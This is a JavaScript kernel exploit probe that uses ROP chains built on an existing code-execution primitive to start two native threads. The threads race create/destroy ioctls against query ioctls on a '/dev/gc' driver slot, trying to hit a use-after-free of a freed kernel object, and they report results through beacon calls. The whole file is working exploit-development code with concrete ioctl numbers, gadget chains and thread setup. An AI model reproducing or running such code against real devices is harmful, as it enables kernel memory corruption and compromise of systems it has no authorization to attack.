// probe571 — two native GC threads race create/destroy vs query.
//
// probe570 put the query loop in a thread but the main thread also did GC
// ioctls; the main blocked on the d_ioctl lock and the renderer stalled.
// Here BOTH actors are native ROP threads on separate stacks:
//   thread A: loop create(slot S); destroy(slot S)
//   thread B: loop query(slot S)
// and the main thread only sleeps, so it never contends the GC lock.
//
// If the handlers are serialized by the driver lock, nothing happens. If the
// query can read the slot between destroy's free and its zeroing, it uses a
// freed 0x98 object (UAF) and the kernel may panic/corrupt.
//
// R0 open | R1 thr_new(A), thr_new(B) | R2 sleep 500ms | R3/R4 idle | finish
const CREATE = 0xc0408121, QUERY = 0xc010811c, DESTROY = 0xc00c810e;
globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = true;

let P = 0, fd = -1, ts = 0;
let B16 = 0, B40 = 0, B0C = 0;
let pA = 0, sA = 0, tA = 0, cA = 0, qA = 0;
let pB = 0, sB = 0, tB = 0, cB = 0, qB = 0;

function w32(b, o, v) { write32(b + o, v >>> 0); }
function zero(b, n) { for (let i = 0; i < n; i++) write8(b + i, 0); }
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  B16 = malloc(0x10); B40 = malloc(0x40); B0C = malloc(0x10); ts = malloc(0x10);
  pA = malloc(0x68); sA = malloc(0x800); tA = malloc(0x100); cA = malloc(8); qA = malloc(8);
  pB = malloc(0x68); sB = malloc(0x800); tB = malloc(0x100); cB = malloc(8); qB = malloc(8);
  globalThis.PROBE_OUTPUTS = [];
}
function emitIoctl(t, o, cmd, buf) {
  const pair = (g, v) => { write64(o, g); write64(o + 8, v); o += 16; };
  pair(t.pop_rax, 54);
  pair(t.pop_rdi, fd);
  pair(t.pop_rsi, cmd);
  pair(t.pop_rdx, buf);
  pair(t.pop_rcx, 0);
  pair(t.pop_r8, 0);
  pair(t.pop_r9, 0);
  write64(o, t.syscall_wrapper); o += 8;
  return o;
}
function buildThread(t, param, stack, tls, ctid, ptid, buildChain) {
  const H = stack + 0x400;
  let o = buildChain(H);
  write64(o, t.pop_rsp); write64(o + 8, H); o += 16;
  zero(param, 0x68);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x08, 0);
  write64(param + 0x10, stack);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tls);
  write64(param + 0x28, 0);
  write64(param + 0x30, ctid);
  write64(param + 0x38, ptid);
  w32(param + 0x40, 0);
  write64(param + 0x48, 0);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const base = Number(t.errno_fn) - OFFSETS.lk_errno;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) {
    zero(B16, 0x10); w32(B16, 0, 2); w32(B16, 4, 0); w32(B16, 8, 0); w32(B16, 12, 0);
    zero(B40, 0x40); w32(B40, 0, 2); w32(B40, 4, 0); w32(B40, 8, 0); w32(B40, 0x2c, 1); w32(B40, 0x38, 0x1000); // valid size class (log2 12)
    zero(B0C, 0x10); w32(B0C, 0, 2); w32(B0C, 4, 0); w32(B0C, 8, 0);
    buildThread(t, pA, sA, tA, cA, qA, (H) => {
      let o = emitIoctl(t, H, CREATE, B40);
      o = emitIoctl(t, o, DESTROY, B0C);
      return o;
    });
    buildThread(t, pB, sB, tB, cB, qB, (H) => emitIoctl(t, H, QUERY, B16));
    beacon('POC', `RACE2|r=1|thrA=create/destroy thrB=query fd=${fd}`);
    flush_beacons();
    return [
      { address: base + 0x1d470, args: [pA, 0x68], tag: 'thrA' },
      { address: base + 0x1d470, args: [pB, 0x68], tag: 'thrB' },
      ER,
    ];
  }
  if (R === 2) {
    write64(ts, 0n); write64(ts + 8, 500000000n);
    beacon('POC', 'RACE2|sleep 500ms');
    flush_beacons();
    return [{ rax: 240, address: t.syscall_wrapper, args: [ts, 0], tag: 'sleep' }, ER];
  }
  return [ER];
}
function poc_done() {
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const v = globalThis.POC_PREV;
    fd = v && v[1] !== null && v[1] !== undefined ? Number(BigInt.asIntN(64, v[1])) : -1;
  }
  return false;
}
function poc_finish() { beacon('POC', 'RACE2DONE|survived'); flush_beacons(); }
